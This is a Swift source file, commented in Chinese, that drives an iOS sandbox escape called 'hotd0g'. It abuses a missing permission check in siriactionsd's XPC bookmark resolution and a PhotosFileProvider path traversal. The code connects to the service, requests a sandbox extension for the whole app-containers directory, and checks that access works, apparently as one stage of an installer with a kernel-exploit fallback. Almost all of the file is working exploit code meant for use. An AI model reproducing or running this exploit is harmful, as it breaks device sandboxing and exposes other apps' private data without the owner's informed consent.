// Hotd0gChannel.swift
// hotd0g 直刷通道：siriactionsd XPC 书签解析漏洞（用户态，无内核、无竞态）。
//
// 来源与致谢：github.com/lostfnm/hotd0g（GPL-3.0，Simon Münch / lostfnm，
// 2026-07-11 公开）。Hotd0gShim.m/.h 原样未改；本文件只做编排：连接、
// 按路径领沙盒扩展、验读写。上游声明支持 iOS 15.0–27.3 (RC)。
//
// 原理（一行版）：siriactionsd 的 resolveBookmarkData 少了权限门，
// 书签里的 FileProvider 标识又不验 HMAC，配合 PhotosFileProvider 的
// 相对路径穿越 / LocalStorage 的 fid=inode，能给任意 mobile 名下的
// 路径领一张沙盒扩展令牌；令牌吃掉后整个进程就能直接读写那个目录。
//
// 与 DarkSword 的关系：hotd0g 是首选（用户态、失败优雅、不闪退），
// DarkSword 内核链降为 17/18 的备选（见 KernelDirectInstaller）。

import Foundation

/// C 层符号声明：Hotd0gBridge.m 里的纯 C 接口，JSON 字符串进出。
/// 返回值指向静态缓冲，下次调用前有效——取到就立刻转成 String。
@_silgen_name("hd0_connect") func hd0_connect() -> UnsafePointer<CChar>?
@_silgen_name("hd0_grant") func hd0_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_photos_grant") func hd0_photos_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_fid_grant") func hd0_fid_grant(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_status") func hd0_status(_ path: UnsafePointer<CChar>?) -> UnsafePointer<CChar>?
@_silgen_name("hd0_drain_logs") func hd0_drain_logs() -> UnsafePointer<CChar>?
@_silgen_name("hd0_reset_connection") func hd0_reset_connection()

enum Hotd0gChannel {

    /// 上游声明的支持范围（不猜兼容：27.3 RC 之后修了）。
    static let supportedRangeNote = "iOS 15.0–27.3（上游声明，26/27 未实测）"

    /// 本机是否在 hotd0g 通道范围内。
    static func isSupported() -> Bool {
        let v = ProcessInfo.processInfo.operatingSystemVersion
        guard v.majorVersion >= 15 else { return false }
        if v.majorVersion < 27 { return true }
        return v.minorVersion <= 3
    }

    // MARK: - JSON 解包

    private static func call(_ raw: UnsafePointer<CChar>?) -> [String: Any] {
        guard let raw else { return [:] }
        let text = String(cString: raw)
        guard let data = text.data(using: .utf8),
              let obj = try? JSONSerialization.jsonObject(with: data),
              let dict = obj as? [String: Any] else { return [:] }
        return dict
    }

    /// 把桥接层攒的日志取走，接到安装日志里（外层 log 已带档位前缀）。
    private static func drainLogs(into log: ((String) -> Void)?) {
        guard let raw = hd0_drain_logs() else { return }
        let text = String(cString: raw)
        guard !text.isEmpty else { return }
        guard let log else { return }
        for line in text.split(separator: "\n") { log("\(line)") }
    }

    // MARK: - 打通访问

    /// 打通到 PosterBoard 容器所在的应用容器目录。
    /// 成功后整个进程可以直接读写 /var/mobile/Containers/Data/Application 子树，
    /// 后面找库、写描述符都用普通文件操作。
    /// 返回 true 表示访问已建立；失败不抛、不崩，交给上层走备选通道。
    static func establishAccess(log: @escaping (String) -> Void) -> Bool {
        // 1. 连 siriactionsd（XPC，用户态；首连可能赶上服务冷启动，没回音就重置连接再敲一次）
        log("连接 VoiceShortcuts 服务…")
        var conn = call(hd0_connect())
        drainLogs(into: log)
        if conn["ok"] as? Bool != true {
            log("第一遍没回音（\(conn["error"] ?? "无回音")），重置连接再敲一次…")
            hd0_reset_connection()
            drainLogs(into: log)
            Thread.sleep(forTimeInterval: 2)
            conn = call(hd0_connect())
            drainLogs(into: log)
        }
        guard conn["ok"] as? Bool == true else {
            let proto = (conn["protocolReal"] as? Bool == true) ? "真实协议" : "本地声明协议"
            log("连接没成（\(conn["error"] ?? "无回音")，接口走的\(proto)）。")
            log("排查提示：两遍都没回音多半是服务没在跑——确认设备上 Siri 与听写是开着的（设置 → Siri 与搜索，屏幕使用时间没限制 Siri），开完重装 App 再试。")
            return false
        }
        log("连接成功（\(conn["control"] ?? "?")）。")

        // 2. 给应用容器目录领扩展（Photos 路线，Containers 子树全覆盖）
        let containersRoot = "/private/var/mobile/Containers/Data/Application"
        log("给应用容器目录领访问权…")
        let grant = call(hd0_photos_grant(containersRoot))
        drainLogs(into: log)
        guard grant["ok"] as? Bool == true else {
            log("容器目录没打通（\(grant["error"] ?? grant["state"] ?? "未知原因")）。")
            return false
        }
        let tokenClass = grant["tokenClass"] as? String ?? "unknown"
        log("访问权到手（令牌 \(tokenClass)）。")

        // 3. 验一验：真能列目录才算通（不写任何东西）
        let status = call(hd0_status(containersRoot))
        drainLogs(into: log)
        let listable = status["listable"] as? Bool ?? false
        guard listable else {
            log("令牌发了，但目录还是列不动，通道不算通。")
            return false
        }
        log("验读写通过，容器目录可列可写。")
        return true
    }
}
